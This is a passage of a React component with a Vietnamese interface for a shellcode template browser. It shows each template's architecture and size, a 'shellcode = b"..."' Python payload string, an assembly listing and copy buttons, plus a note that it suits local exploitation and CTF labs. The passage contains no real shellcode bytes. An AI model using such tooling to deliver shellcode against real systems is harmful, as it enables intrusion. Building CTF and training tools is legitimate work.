                <div className="font-bold truncate">{tm.name}</div>
                <div className="flex justify-between text-[10px] text-gray-500 mt-1">
                  <span>Nền tảng: {tm.arch}</span>
                  <span>Kích thước: {tm.size} bytes</span>
                </div>
              </button>
            ))}
          </div>
        </div>

        {/* Right Details Panel */}
        <div className="md:col-span-8 bg-[#050505] border border-[#1f1f23] p-5 rounded-lg flex flex-col justify-between">
          <div className="space-y-4">
            <div className="flex justify-between items-start border-b border-[#1f1f23] pb-3">
              <div>
                <h4 className="text-sm font-bold text-white font-mono">{selectedTemplate.name}</h4>
                <p className="text-xs text-gray-450 mt-1">{selectedTemplate.description}</p>
              </div>
              <span className="px-2 py-0.5 text-[10px] font-mono border border-emerald-500/30 text-emerald-400 bg-emerald-500/5 rounded font-bold uppercase">
                {selectedTemplate.arch} | {selectedTemplate.size} bytes
              </span>
            </div>

            {/* Hex Shellcode Bytes representation */}
            <div className="space-y-1.5 text-left">
              <div className="flex justify-between items-center text-xs font-mono">
                <span className="text-amber-400 font-bold">PYTHON PAYLOAD STRING:</span>
                <button
                  onClick={handleCopyBytes}
                  className="flex items-center gap-1 text-[10px] text-gray-400 hover:text-emerald-400 transition cursor-pointer"
                >
                  {copiedBytes ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                  {copiedBytes ? 'Đã sao chép' : 'Sao chép payload'}
                </button>
              </div>
              <div className="p-3 bg-[#0c0c0e] rounded border border-amber-950/35 font-mono text-amber-200 text-xs break-all leading-relaxed select-all">
                shellcode = b"{selectedTemplate.bytes}"
              </div>
            </div>

            {/* Assembly block */}
            <div className="space-y-1.5 text-left">
              <div className="flex justify-between items-center text-xs font-mono">
                <span className="text-gray-400 font-bold flex items-center gap-1">
                  <Code className="w-3.5 h-3.5 text-emerald-400" />
                  MÃ NHO NĂM (ASSEMBLY - ASM):
                </span>
                <button
                  onClick={handleCopyAsm}
                  className="flex items-center gap-1 text-[10px] text-gray-400 hover:text-emerald-400 transition cursor-pointer"
                >
                  {copiedAsm ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                  {copiedAsm ? 'Đã sao chép' : 'Sao chép mã nguổn'}
                </button>
              </div>
              <pre className="p-3 bg-[#0c0c0e] rounded border border-[#1f1f23] font-mono text-emerald-400 text-xs overflow-x-auto max-h-[160px] leading-relaxed">
                {selectedTemplate.assembly}
              </pre>
            </div>
          </div>

          <div className="text-[10px] mt-4 font-mono text-gray-500 border-t border-[#1f1f23] pt-3">
            * Cảnh báo: Các shellcode trên được đóng gói tối giản sử dụng các thanh ghi trống và syscall cơ bản. Phù hợp cho khai thác cục bộ hoặc các phòng CTF an toàn.
          </div>
        </div>
      </div>
    </div>
  );
}
